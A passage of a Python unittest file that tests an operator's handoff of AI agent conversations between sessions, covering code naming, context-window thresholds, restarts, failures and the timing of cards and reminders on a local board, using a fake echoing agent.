        self.assertTrue(joined.startswith("This message came while another turn of yours was still open"), joined[:200])
        self.assertIn("is posted only on card %s, this one" % seen["card"], joined)
        self.assertIn("with no card attached", joined)

    def test_the_next_card_after_start_fresh_opens_a_new_conversation_with_the_text_first(self):
        mine, lane, folder = self.started("fresh")
        before = self.entry(lane)
        pgid = mine._running[lane].client.pgid
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        self.assertEqual(mine.running(), [])
        with self.assertRaises(ProcessLookupError):
            os.killpg(pgid, 0)
        self.assertEqual(self.logged("closed"), ["fake-session-1"])
        ended = self.entry(lane)
        self.assertEqual((ended["state"], ended["session"], ended["name"]), ("off", "fake-session-1", before["name"]))
        self.assertEqual((ended["fresh"]["doc"], ended["fresh"]["session"]), (None, None))
        self.assertNotIn("release checklist", (self.folder / "agents.json").read_text())       # no message text
        self.assertTrue(any("starts a new conversation from the previous one's handoff" in n for n in mine.notes))

        card = self.next_card(mine, lane, folder, "words of the second card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the second card")
        self.assertEqual(self.logged("new_session"), ["fake-session-1", "fake-session-2"])
        self.assertEqual(self.picked_up(), [])
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, card)), first)
        self.assertTrue(first.endswith("words of the second card"))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        moved = self.entry(lane)
        self.assertEqual(moved["past_sessions"], ["fake-session-1"])
        self.assertIsNone(moved["fresh"])
        self.assertEqual((before["name"], moved["name"]), ("haiku-default-irm-06-1", "opus-default-irm-06-1"))
        self.assertEqual((before["names"], moved["names"]), (["haiku-default-irm-06-1"], ["haiku-default-irm-06-1", "opus-default-irm-06-1"]))
        self.assertEqual((moved["state"], moved["introduced"], moved["started"]), ("running", True, LATER))
        self.assertNotIn("release checklist", (self.folder / "agents.json").read_text())
        # the next card goes on in the new conversation, and nothing is said again
        card = self.say(lane, "Third", "words of the third card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the third card")
        self.assertTrue(self.prompts_seen()[-1].startswith("Card %s:" % card))
        self.assertEqual(sum(lanes.previous_line("haiku-default-irm-06-1") in p for p in self.prompts_seen()), 1)

    def test_a_second_conversation_of_a_model_on_a_day_takes_the_second_name_and_names_the_one_it_continues(self):
        mine, lane, folder = self.started("again-name")
        self.assertEqual(self.entry(lane)["name"], "haiku-default-irm-06-1")
        mine.model = "haiku"        # the new conversation runs on the same model, the same day
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        with mock.patch.object(lanes, "now", lambda: LATER):
            card = self.next_card(mine, lane, folder, "words of the second card")
            self.assertEqual(self.reply_of(card), "ECHO: words of the second card")
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        moved = self.entry(lane)
        again = lanes.agent_names.joined("haiku", None, "irm-06", 2)
        self.assertEqual(again, "haiku-default-irm-06-2")
        self.assertEqual((moved["name"], moved["names"]), (again, ["haiku-default-irm-06-1", again]))
        self.assertEqual(moved["told"], {"name": again, "day": "irm-06", "cheaper": lanes.CHEAPER_NONE})
        # its first message says what it is, named so, and names the conversation it continues
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, card)), first)
        self.assertIn("Your code name is haiku-default-irm-06-2:", first)
        self.assertIn("This project's previous conversation, haiku-default-irm-06-1, has ended, and this one continues its work.",
                      first)

    def test_the_conversation_a_handoff_continues_is_named_only_when_it_has_a_code_name(self):
        mine, lane, folder = self.started("old-previous")
        # a conversation an earlier operator named: its form of name is not a code name, so the line names none
        mine.record.update(lane, name=lane + "-haiku-20261106_221351Z")
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        card = self.next_card(mine, lane, folder, "words of the second card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the second card")
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, card, previous=None)), first)
        self.assertIn("This project's previous conversation has ended, and this one continues its work.", first)

    def test_a_name_given_to_a_new_conversation_is_kept_apart_until_it_answers_but_is_never_given_twice(self):
        mine, lane, folder = self.started("kept-apart", FAKE_ACP_STALL="1")
        mine.model = "haiku"
        doc = self.root / "handoff-kept-apart.md"
        doc.write_text(HANDOFF)
        self.assertTrue(mine.start_fresh(lane, HANDOFF, str(doc)))
        card = self.next_card(mine, lane, folder, "stall here")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [card], 10))
        during = self.entry(lane)
        # the record stays on the previous conversation, whose name it keeps, and lists the new one's already
        self.assertEqual((during["name"], during["names"]), ("haiku-default-irm-06-1", ["haiku-default-irm-06-1", "haiku-default-irm-06-2"]))
        self.assertEqual(during["fresh"]["entry"]["name"], "haiku-default-irm-06-2")
        mine.close_all()
        # a restart brings the new conversation back with the name it was given; nothing is given a second time
        again = self.generation()
        for thread in again.reload():
            thread.join(60)
        self.assertEqual(again.running(), [lane], again.notes)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 20))
        moved = self.entry(lane)
        self.assertEqual((moved["name"], moved["names"]), ("haiku-default-irm-06-2", ["haiku-default-irm-06-1", "haiku-default-irm-06-2"]))

    # -- commit
    def test_the_record_moves_to_the_new_conversation_only_once_its_first_turn_ends(self):
        mine, lane, folder = self.started("commit", FAKE_ACP_TAKES="3")
        before = self.entry(lane)
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        card = self.next_card(mine, lane, folder, "take your time")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [card], 10))
        during = self.entry(lane)
        self.assertEqual((during["session"], during["name"], during.get("past_sessions")),
                         ("fake-session-1", before["name"], None))
        self.assertEqual(during["fresh"]["session"], "fake-session-2")
        self.assertEqual(during["started"], FIXED)
        board = server()
        with mock.patch.object(board, "DATA", self.board.data):
            self.assertEqual(board._operator_session_ids(), ["fake-session-1", "fake-session-2"])
        self.assertEqual(self.reply_of(card), "ECHO: take your time")
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        after = self.entry(lane)
        self.assertEqual((after["past_sessions"], after["fresh"]), (["fake-session-1"], None))
        with mock.patch.object(board, "DATA", self.board.data):
            self.assertEqual(board._operator_session_ids(), ["fake-session-2", "fake-session-1"])
        self.assertTrue(any("the record moved to it" in n for n in mine.notes), mine.notes)

    def test_the_cards_a_result_was_held_for_are_each_conversations_own(self):
        # a result of the previous conversation's held for the person's words is not the new one's to say, and one
        # the new conversation holds before its first answer is kept when the record moves to it
        mine, lane, folder = self.started("held-own", FAKE_ACP_TAKES="3")
        mine.record.update(lane, held_cards=["old-card"])
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        card = self.next_card(mine, lane, folder, "take your time")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [card], 10))
        fresh = mine._running[lane]
        with fresh._results_cv:
            fresh._held_cards.add("new-card")
        fresh._record_held()
        during = self.entry(lane)
        self.assertEqual(during["held_cards"], ["old-card"])        # the record stays the previous conversation's
        self.assertEqual(during["fresh"]["entry"]["held_cards"], ["new-card"])
        self.assertEqual(self.reply_of(card), "ECHO: take your time")
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        self.assertEqual(self.entry(lane)["held_cards"], ["new-card"])

    def test_the_board_counts_each_conversation_once(self):
        board = server()
        data = Path(tempfile.mkdtemp(prefix="operator-handoff-data-", dir="/tmp"))
        self.addCleanup(shutil.rmtree, data, True)
        (data / "operator").mkdir()
        entries = [{"lane": "a", "session": "s2", "past_sessions": ["s1", "s2"], "fresh": {"session": "s2"}},
                   {"lane": "b", "session": "s3", "fresh": {"doc": None, "since": 1, "session": None}},
                   {"lane": "c", "session": "s4", "fresh": "not a mark"}]
        (data / "operator" / "agents.json").write_text(json.dumps({"version": 1, "agents": entries}))
        with mock.patch.object(board, "DATA", data):
            self.assertEqual(board._operator_session_ids(), ["s2", "s1", "s3", "s4"])

    # -- running
    def test_nothing_ends_while_a_turn_is_open(self):
        mine, lane, _ = self.started("turn-open", FAKE_ACP_STALL="1")
        card = self.say(lane, "Stuck", "stall here")
        # the operator's own record of the open turn, not the board's claim, which comes a moment before the agent
        # has the card (a claim not yet confirmed is let go when the agent goes off)
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [card], 10))
        self.assertFalse(mine.start_fresh(lane, HANDOFF))
        self.stays(mine, lane)
        self.assertNotIn("fresh", self.entry(lane))
        self.assertEqual(self.logged("closed"), [])

    def test_nothing_ends_while_a_tool_call_is_open_and_the_agent_takes_cards_after(self):
        mine, lane, _ = self.started("call-open", FAKE_ACP_BACKGROUND="1")
        card = self.say(lane, "Build", "open a call")
        self.assertTrue(self.reply_of(card))
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        self.assertEqual(mine._running[lane].client.open_calls(), 1)
        self.assertFalse(mine.start_fresh(lane, HANDOFF))
        self.stays(mine, lane)
        self.assertNotIn("fresh", self.entry(lane))
        card = self.say(lane, "End", "end the call")
        self.assertEqual(self.reply_of(card), "ECHO: end the call")
        self.assertTrue(until(lambda: mine._running[lane].client.open_calls() == 0, 10))
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        self.assertEqual(mine.running(), [])

    def test_nothing_ends_while_a_request_for_the_persons_ok_waits(self):
        mine, lane, _ = self.started("asking", FAKE_ACP_PERMISSION="both")
        self.say(lane, "Ask", "run something")
        self.assertTrue(until(lambda: (self.entry(lane) or {}).get("asking"), 15))
        self.assertFalse(mine.start_fresh(lane, HANDOFF))
        self.stays(mine, lane)
        self.assertNotIn("fresh", self.entry(lane))

    # -- off
    def test_an_agent_that_went_off_gets_the_mark_alone(self):
        mine, lane, folder = self.started("went-off")
        self.move(34)
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.assertEqual(self.entry(lane)["state"], "off")
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        marked = self.entry(lane)
        self.assertEqual((marked["state"], marked["session"]), ("off", "fake-session-1"))
        self.assertIsInstance(marked["fresh"], dict)
        self.assertEqual(self.logged("closed"), ["fake-session-1"])      # going off closed it, nothing else
        card = self.next_card(mine, lane, folder, "words after the quiet")
        self.assertEqual(self.reply_of(card), "ECHO: words after the quiet")
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, card)))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        self.assertEqual(self.entry(lane)["past_sessions"], ["fake-session-1"])

    # -- restart
    def test_a_restart_during_the_first_turn_brings_the_new_conversation_back_for_its_card(self):
        mine, lane, folder = self.started("restart-mid", FAKE_ACP_STALL="1")
        doc = self.root / "handoff-restart-mid.md"
        doc.write_text(HANDOFF)
        self.assertTrue(mine.start_fresh(lane, HANDOFF, str(doc)))
        card = self.next_card(mine, lane, folder, "stall here")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [card], 10))
        self.assertEqual(self.entry(lane)["fresh"]["session"], "fake-session-2")
        kept = self.entry(lane)["fresh"]["entry"]
        self.assertEqual((kept["session"], kept["introduced"], kept["started"]), ("fake-session-2", True, LATER))
        mine.close_all()        # the operator ends in the middle of the new conversation's first turn
        left = self.entry(lane)
        self.assertEqual((left["state"], left["session"], left["working"]), ("running", "fake-session-1", [card]))

        again = self.generation()
        for thread in again.reload():
            thread.join(60)
        self.assertEqual(again.running(), [lane], again.notes)
        # the turn cut off was the new conversation's, so that one comes back, and the old one is not resumed
        self.assertEqual(self.picked_up(), [("resume", "fake-session-2")])
        self.assertTrue(any("is the new conversation from a handoff" in n for n in again.notes), again.notes)
        # its card goes to it again, with the line saying its earlier turn was lost, and is answered once
        reply = self.reply_of(card)
        self.assertTrue(reply.startswith("ECHO: "), reply)
        self.assertTrue(self.prompts_seen()[-1].startswith("Card %s:" % card))
        self.assertNotIn(PREVIOUS_WORDS, self.prompts_seen()[-1])     # it was told it already
        # the record stayed on the previous conversation until then, and moves now
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        moved = self.entry(lane)
        self.assertEqual((moved["past_sessions"], moved["fresh"], moved["name"]),
                         (["fake-session-1"], None, kept["name"]))
        self.assertEqual(self.posts()[card], 1)

    def test_a_restart_before_the_next_card_starts_the_new_conversation_from_the_marks_file(self):
        mine, lane, folder = self.started("restart-doc")
        doc = self.root / "handoff-restart-doc.md"
        doc.write_text(HANDOFF)
        self.assertTrue(mine.start_fresh(lane, HANDOFF, str(doc)))
        mine.close_all()
        again = self.generation()
        for thread in again.reload():
            thread.join(60)
        self.assertEqual(again.running(), [])
        card = self.next_card(again, lane, folder, "words after the restart")
        self.assertEqual(self.reply_of(card), "ECHO: words after the restart")
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, card)))
        self.assertEqual(self.picked_up(), [])
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))

    def test_a_restart_before_the_next_card_with_no_file_goes_on_with_the_old_conversation(self):
        mine, lane, folder = self.started("restart-no-doc")
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        mine.close_all()
        again = self.generation()
        card = self.next_card(again, lane, folder, "words after the restart")
        self.assertEqual(self.reply_of(card), "ECHO: words after the restart")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        kept = self.entry(lane)
        self.assertEqual((kept["session"], kept["fresh"], kept.get("past_sessions")), ("fake-session-1", None, None))
        self.assertTrue(any("did not start a new conversation from a handoff" in n for n in again.notes), again.notes)
        self.assertNotIn(PREVIOUS_WORDS, self.prompts_seen()[-1])

    # -- fails
    def test_a_new_conversation_that_cannot_start_has_the_old_one_picked_up(self):
        mine, lane, folder = self.started("start-fails")
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        mine.table["fake"]["env"]["FAKE_ACP_NEW_SESSION"] = "fail"
        card = self.next_card(mine, lane, folder, "words of the second card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the second card")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        kept = self.entry(lane)
        self.assertEqual((kept["state"], kept["session"], kept.get("past_sessions")), ("running", "fake-session-1", None))
        self.assertIsInstance(kept["fresh"], dict)      # kept for the next try
        self.assertTrue(any("could not start a new conversation" in n for n in mine.notes), mine.notes)
        self.assertTrue(self.prompts_seen()[-1].startswith("Card %s:" % card))

    def test_a_new_conversation_that_fails_on_its_card_leaves_the_record_on_the_old_one(self):
        mine, lane, folder = self.started("turn-fails", FAKE_ACP_CRASH="1")
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        card = self.next_card(mine, lane, folder, "crash here")
        self.assertTrue(until(lambda: self.entry(lane)["state"] == "failed", 20), mine.notes)
        kept = self.entry(lane)
        self.assertEqual((kept["session"], kept.get("past_sessions")), ("fake-session-1", None))
        self.assertEqual(kept["failures"], {"card": card, "count": 1})
        self.assertEqual(kept["fresh"]["session"], "fake-session-2")
        board = server()
        with mock.patch.object(board, "DATA", self.board.data):
            self.assertEqual(board._operator_session_ids(), ["fake-session-1", "fake-session-2"])

    # -- the record
    def test_a_record_whose_fresh_is_not_a_mark_picks_its_conversation_up(self):
        lane, folder = self.lane("unset")
        self.sessions.write_text(json.dumps(["fake-session-1"]))
        entry = {"name": "helper", "agent": "fake", "session": "fake-session-1", "lane": lane,
                 "folder": str(folder.resolve()), "program_folder": None, "cards": [], "working": [],
                 "started": 1793800000, "model": "Haiku", "effort": None, "mode": "auto", "usage": None,
                 "state": "off", "reason": None, "introduced": True, "fresh": "not a mark"}
        (self.folder / "agents.json").write_text(json.dumps({"version": 1, "agents": [entry]}))
        mine = self.generation()
        card = self.next_card(mine, lane, folder, "words of a card")
        self.assertEqual(self.reply_of(card), "ECHO: words of a card")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertEqual(self.logged("new_session"), [])

    def test_an_empty_text_a_relative_path_and_an_unknown_lane_are_turned_down(self):
        mine, lane, _ = self.started("refused")
        before = self.entry(lane)
        self.assertFalse(mine.start_fresh(lane, "  \n"))
        self.assertFalse(mine.start_fresh(lane, HANDOFF, "handoffs/relative.md"))
        self.assertFalse(mine.start_fresh("no-such-lane", HANDOFF))
        self.assertEqual(self.entry(lane), before)
        self.assertEqual(mine.running(), [lane])

    # -- due
    def test_a_conversation_at_or_above_the_threshold_is_due_once_while_it_stays_so(self):
        self.no_handoff()
        self.use(65999)        # just under 33 percent of 200000
        mine, lane, _ = self.started("due-once")
        self.assertIsNone(self.entry(lane).get("handoff"))
        self.use(66000)         # 33 percent
        card = self.say(lane, "Second", "words of the second card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the second card")
        self.assertTrue(until(lambda: self.stage(lane) == "due", 10))
        marked = self.entry(lane)["handoff"]
        self.assertEqual((marked["doc"], marked["tries"]), (None, 0))
        self.assertIsInstance(marked["since"], int)
        self.use(150000)
        card = self.say(lane, "Third", "words of the third card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the third card")
        self.assertTrue(until(lambda: self.entry(lane)["usage"] == {"used": 150000, "size": 200000}, 10))
        self.assertEqual(self.entry(lane)["handoff"], marked)       # written once
        self.assertEqual(self.said(mine, "a handoff is due for lane %s" % lane), 1)
        self.assertEqual(self.said(mine, "at 33% of its context window (66000 of 200000 tokens), at or above "
                                         "the auto-handoff threshold of 33%"), 1)
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])       # nothing else changed
        self.assertNotIn("words of the", (self.folder / "agents.json").read_text())

    def test_a_report_with_no_positive_size_makes_nothing_due(self):
        self.use(1000)
        mine, lane, _ = self.started("no-size")
        for report in ({"used": 190000}, {"used": 190000, "size": 0}, {"used": 190000, "size": -5}):
            self.usage.write_text(json.dumps(report))
            card = self.say(lane, "Card", "words")
            self.assertEqual(self.reply_of(card), "ECHO: words")
            self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        self.assertIsNone(self.entry(lane).get("handoff"))
        self.assertEqual(self.said(mine, "a handoff is due"), 0)

    def test_a_conversation_already_above_the_threshold_is_due_at_its_next_report(self):
        lane, folder = self.lane("above")
        self.sessions.write_text(json.dumps(["fake-session-1"]))
        entry = {"name": "helper", "agent": "fake", "session": "fake-session-1", "lane": lane,
                 "folder": str(folder.resolve()), "program_folder": None, "cards": [], "working": [],
                 "started": 1793800000, "model": "Haiku", "effort": None, "mode": "auto",
                 "usage": {"used": 700000, "size": 1000000}, "state": "off", "reason": None, "introduced": True}
        (self.folder / "agents.json").write_text(json.dumps({"version": 1, "agents": [entry]}))
        self.use(700000, 1000000)
        mine = self.generation()
        calls = self.hook(mine)
        card = self.say(lane, "Card", "words of a card")
        wanted = [{"lane": lane, "folder": str(folder), "project": folder.name, "since": time.time(), "trusted": True}]
        for thread in mine.want(wanted):
            thread.join(60)
        # the card goes to the conversation as before; its report makes it due
        self.assertEqual(self.reply_of(card), "ECHO: words of a card")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertTrue(until(lambda: self.stage(lane) == "due", 10))
        self.assertEqual(calls, [])
        self.assertEqual(self.said(mine, "at 70% of its context window (700000 of 1000000 tokens)"), 1)

    # -- tuned
    def test_lowering_the_threshold_makes_a_conversation_due_and_raising_it_clears_the_mark(self):
        self.use(140000)        # 70 percent
        mine, lane, _ = self.started("tuned")
        self.assertTrue(until(lambda: self.stage(lane) == "due", 10))      # at the default, 33
        mine.follow_handoff(80)
        self.assertIsNone(self.entry(lane)["handoff"])
        self.assertEqual(self.said(mine, "the auto-handoff threshold is now 80%, above the conversation's 70%"), 1)
        mine.follow_handoff("75")       # a saved value's digits
        self.assertEqual(mine.handoff_percent, 75)
        self.assertIsNone(self.entry(lane)["handoff"])
        mine.follow_handoff(70)
        self.assertEqual(self.stage(lane), "due")       # 70 of 70: at it
        mine.follow_handoff("34")       # any whole percent from 10 to 80 is followed
        self.assertEqual(mine.handoff_percent, 34)
        self.assertEqual(self.stage(lane), "due")
        mine.follow_handoff("150")      # outside the range: the default
        self.assertEqual(mine.handoff_percent, agent_names.HANDOFF_DEFAULT)
        self.assertEqual(self.stage(lane), "due")
        self.assertEqual(self.said(mine, "the auto-handoff threshold is 33% of a conversation's context window"), 1)
        self.assertEqual(mine.running(), [lane])

    def test_a_threshold_raised_while_the_agent_is_off_clears_the_mark_before_its_next_card(self):
        self.use(140000)
        mine, lane, folder = self.started("raised-off")
        self.assertTrue(until(lambda: self.stage(lane) == "due", 10))
        self.move(34)
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.assertEqual(self.stage(lane), "due")       # the record keeps it while the agent is off
        mine.follow_handoff(80)
        self.assertEqual(self.stage(lane), "due")       # judged at its next look
        calls = self.hook(mine)
        card = self.next_card(mine, lane, folder, "words after the quiet")
        self.assertEqual(self.reply_of(card), "ECHO: words after the quiet")
        self.assertIsNone(self.entry(lane)["handoff"])
        self.assertEqual(calls, [])
        self.assertEqual(self.said(mine, "the auto-handoff threshold is now 80%"), 1)

    # -- compact
    def test_the_agents_own_compaction_clears_a_due_handoff(self):
        self.no_handoff()
        self.use(150000)
        mine, lane, _ = self.started("compacted")
        self.assertTrue(until(lambda: self.stage(lane) == "due", 10))
        self.use(20000)
        card = self.say(lane, "Second", "words of the second card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the second card")
        self.assertTrue(until(lambda: self.entry(lane)["handoff"] is None, 10))
        # the note is written after the record is cleared and the code name forgotten (lanes.py), so wait for it
        cleared = ("a handoff is no longer due for lane %s: its agent compacted the conversation to 10%% of its "
                   "context window, under the auto-handoff threshold of 33%%" % lane)
        self.assertTrue(until(lambda: self.said(mine, cleared), 10), mine.notes)
        self.assertEqual(self.said(mine, cleared), 1)
        # what it was told of its name is forgotten with the compaction, so its next card says it again
        self.assertIsNone(self.entry(lane)["told"])
        # due again once it fills again
        self.use(160000)
        card = self.say(lane, "Third", "words of the third card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the third card")
        self.assertTrue(self.prompts_seen()[-1].startswith("Facilitator's operator now gives each conversation a "
                                                           "code name.\n- Your code name is haiku-default-irm-06-1:"),
                        self.prompts_seen()[-1])
        self.assertTrue(until(lambda: self.stage(lane) == "due", 10))
        self.assertEqual(self.said(mine, "a handoff is due for lane %s" % lane), 2)

    # -- moment
    def test_from_the_safe_moment_the_lane_takes_no_card_and_cards_and_reminders_wait_on_the_board(self):
        self.use(1000)
        mine, lane, folder = self.started("moment", wait=2)
        hold = threading.Event()
        self.addCleanup(hold.set)
        calls = self.hook(mine, hold)
        self.goes_ahead()
        self.use(150000)
        card = self.say(lane, "Second", "words of the second card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the second card")
        self.assertTrue(until(lambda: calls, 10), mine.notes)
        # nothing of the agent runs, and it takes no card
        self.assertEqual((calls[0]["off_now"], calls[0]["open"]), (True, 0))
        told = len(self.prompts_seen())
        waiting = self.say(lane, "Third", "words that wait")
        at = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() + 2))
        status, said = self.board.call("POST", "/schedule?box=" + card,
                                       json.dumps({"text": "Check the build", "at": at}))
        self.assertEqual(status, 200, said)
        # the board wants the lane, and no second agent starts for it
        wanted = [{"lane": lane, "folder": str(folder), "project": folder.name, "since": time.time(),
                   "trusted": True}]
        self.assertEqual(mine.want(wanted), [])
        # the card and the reminder wait on the board (it looks at its schedules every 30 seconds)
        self.assertTrue(until(lambda: self.unread(lane) >= 2, 45))
        self.assertFalse(self.board.holds_claim(lane))
        self.assertEqual(len(self.prompts_seen()), told)
        self.assertEqual(len(calls), 1)
        self.assertEqual(self.said(mine, "reached a safe moment for the due handoff of lane %s" % lane), 1)
        hold.set()
        # no handoff went ahead, so the old conversation takes both
        self.assertEqual(self.reply_of(waiting), "ECHO: words that wait")
        self.assertTrue(until(lambda: any("Check the build" in p for p in self.prompts_seen()), 20))
        self.assertTrue(until(lambda: self.unread(lane) == 0, 10))
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        self.assertEqual(self.picked_up(), [])
        self.assertEqual(mine.running(), [lane])
        self.assertEqual(self.stage(lane), "due")

    def test_a_card_waiting_at_the_end_of_a_due_turn_does_not_hold_the_safe_moment_back(self):
        self.use(150000)
        mine, lane, _ = self.started("before", TURNS_END, wait=2, FAKE_ACP_TAKES="2")
        self.assertTrue(until(lambda: self.said(mine, "reached a safe moment") == 1, 10), mine.notes)
        self.goes_ahead()
        hold = threading.Event()
        self.addCleanup(hold.set)
        calls = self.hook(mine, hold)
        first = self.say(lane, "Long", "take your time")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [first], 10))
        second = self.say(lane, "Meanwhile", "words that came meanwhile")
        self.assertEqual(self.reply_of(first), "ECHO: take your time")
        # the moment comes as the turn ends, with the second card waiting on the board
        self.assertTrue(until(lambda: calls, 10), mine.notes)
        self.assertEqual((calls[0]["off_now"], calls[0]["open"]), (True, 0))
        self.assertFalse(self.board.card(second).get("reply"))
        self.assertEqual(sum("words that came meanwhile" in p for p in self.prompts_seen()), 0)
        self.assertGreaterEqual(self.unread(lane), 1)
        # no handoff went ahead (the hook), so the same conversation takes it afterwards
        hold.set()
        self.assertEqual(self.reply_of(second), "ECHO: words that came meanwhile")
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])

    def test_a_due_conversation_hands_off_at_its_turns_end_and_the_waiting_card_goes_to_the_new_conversation(self):
        mine, lane, folder, handoffs = self.writes("first-end", entry=TURNS_END, FAKE_ACP_TAKES="2")
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.use(150000)
            first = self.say(lane, "Long", "take your time")
            self.assertTrue(until(lambda: self.entry(lane)["working"] == [first], 10))
            waiting = self.say(lane, "Meanwhile", "words that wait for the new conversation")
            self.assertEqual(self.reply_of(first), "ECHO: take your time")
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes[-8:]))
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        # the old conversation never saw the card: it stayed on the board
        self.assertFalse(self.board.card(waiting).get("reply"))
        self.assertEqual(sum("words that wait for the new conversation" in p for p in self.prompts_seen()), 0)
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.use(20000)
        self.wants(mine, lane, folder)
        self.assertEqual(self.reply_of(waiting), "ECHO: words that wait for the new conversation")
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        self.assertEqual(self.posts()[waiting], 1)

    def test_a_reminder_that_goes_off_while_the_doc_is_written_reaches_the_new_conversation(self):
        # the doc turn outlasts the board's look at its schedules (every 30 seconds), so the reminder goes off in it
        mine, lane, folder, handoffs = self.writes("reminder-doc", FAKE_ACP_HANDOFF_SECONDS="40")
        with mock.patch.object(lanes, "now", lambda: LATER):
            card = self.due_now(lane)
            self.assertTrue(until(lambda: len(self.handoff_prompts()) == 1, 20), mine.notes)
            at = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() + 2))
            status, said = self.board.call("POST", "/schedule?box=" + card,
                                           json.dumps({"text": "Check the build", "at": at}))
            self.assertEqual(status, 200, said)
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 60), (self.entry(lane), mine.notes[-8:]))
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        # it went off while the doc was written, and the old conversation never saw it
        self.assertGreaterEqual(self.unread(lane), 1)
        self.assertFalse(any("Check the build" in p for p in self.prompts_seen()))
        self.use(20000)
        self.wants(mine, lane, folder)
        self.assertTrue(until(lambda: any("Check the build" in p for p in self.prompts_seen()), 20))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        self.assertTrue(until(lambda: self.unread(lane) == 0, 10))

    def test_a_card_waiting_past_the_boards_hold_at_a_due_turns_end_is_not_handed_over_as_the_reply_lands(self):
        # the card waits longer than the board holds a card back while the person may still be writing (3.5
        # seconds), so the board would hand it to the listen call open the instant the turn's reply lands
        mine, lane, folder, handoffs = self.writes("past-hold", entry=TURNS_END, FAKE_ACP_TAKES="6")
        real, passed = mine.hand_off, []

        def hand_off(one):
            if not passed:
                passed.append(True)
                return False        # the first moment, at the end of the card that makes it due, passes
            return real(one)

        mine.hand_off = hand_off
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.due_now(lane)
            self.assertTrue(until(lambda: passed, 10), mine.notes[-8:])
            first = self.say(lane, "Long", "take your time")
            self.assertTrue(until(lambda: self.entry(lane)["working"] == [first], 10))
            waiting = self.say(lane, "Meanwhile", "words that wait past the hold")
            self.assertEqual(self.reply_of(first), "ECHO: take your time")
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes[-8:]))
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        # the old conversation never saw the card: it stayed on the board
        self.assertFalse(self.board.card(waiting).get("reply"))
        self.assertEqual(sum("words that wait past the hold" in p for p in self.prompts_seen()), 0)
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.use(20000)
        self.wants(mine, lane, folder)
        self.assertEqual(self.reply_of(waiting), "ECHO: words that wait past the hold")
        self.assertEqual((self.posts()[first], self.posts()[waiting]), (1, 1))

    def test_a_turn_running_at_a_due_handoff_is_never_cut_with_cards_waiting(self):
        mine, lane, calls = self.due_and_idle("moment-waiting", FAKE_ACP_TAKES="3")
        first = self.say(lane, "Long", "take your time")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [first], 10))
        self.say(lane, "Meanwhile", "a card that waits")
        self.assertEqual(mine._running[lane].client.turns_open(), 1)
        self.nothing_comes(calls, 1, 1.5)       # the turn is open: no moment, though a card waits
